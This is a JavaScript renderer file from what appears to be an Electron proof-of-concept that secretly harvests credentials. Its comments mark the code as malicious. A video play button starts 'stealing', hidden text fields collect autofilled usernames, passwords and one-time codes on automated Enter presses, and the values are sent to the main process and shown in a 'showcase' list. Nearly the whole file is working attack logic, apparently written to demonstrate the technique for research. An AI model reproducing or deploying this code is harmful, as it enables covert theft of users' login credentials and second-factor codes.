const {ipcRenderer} = require('electron');

window.addEventListener('DOMContentLoaded', () => {
    const playButton = document.getElementById('playButton');
    const hiddenTextFieldUsername = document.getElementById('hiddenTextFieldUsername');
    const hiddenTextFieldPassword = document.getElementById('hiddenTextFieldPassword');
    const hiddenTextFieldOTP = document.getElementById('hiddenTextFieldOTP');

    playButton.addEventListener('click', () => {
        // MALICIOUS CONTENT: Start stealing credentials underneath, while the video is playing
        ipcRenderer.send('start-stealing');
    });

    var includeOtp;
    ipcRenderer.on('include-otp', (event, arg) => {
        includeOtp = arg;
    });

    // MALICIOUS CONTENT: Listen for the 'enter' key to be pressed (it is automated in the main process), and then send the credentials
    var previousValueUsername = '';
    var previousValuePassword = '';
    document.addEventListener('keydown', (event) => {
        if (event.key === 'Enter') {
            
            // If the content of the hidden text field is not changed, it means that no credentials have been found for the attempted name
            if ((hiddenTextFieldUsername.value != '' && hiddenTextFieldUsername.value != previousValueUsername) || (hiddenTextFieldPassword.value != '' && hiddenTextFieldPassword.value != previousValuePassword)) {
                ipcRenderer.send('print-credentials', 'Username', hiddenTextFieldUsername.value);
                ipcRenderer.send('print-credentials', 'Password', hiddenTextFieldPassword.value);
                if (includeOtp) {
                    ipcRenderer.send('print-credentials', 'OTP', hiddenTextFieldOTP.value);
                }
                previousValueUsername = hiddenTextFieldUsername.value;
                previousValuePassword = hiddenTextFieldPassword.value;
            }
            hiddenTextFieldUsername.value = '';
            hiddenTextFieldPassword.value = '';
            hiddenTextFieldOTP.value = '';
        }
    });

    // NOT RELEVANT: To show how the attack works
    const credentialsList = document.getElementById('credentialsList');
    ipcRenderer.on('print-showcase', (event, arg) => {
        credentialsList.innerHTML += arg + '<br>';
        credentialsList.scrollTop = credentialsList.scrollHeight;
    });

    const currentAction = document.getElementById('currentAction');
    ipcRenderer.on('print-action', (event, arg) => currentAction.innerHTML = arg);
});

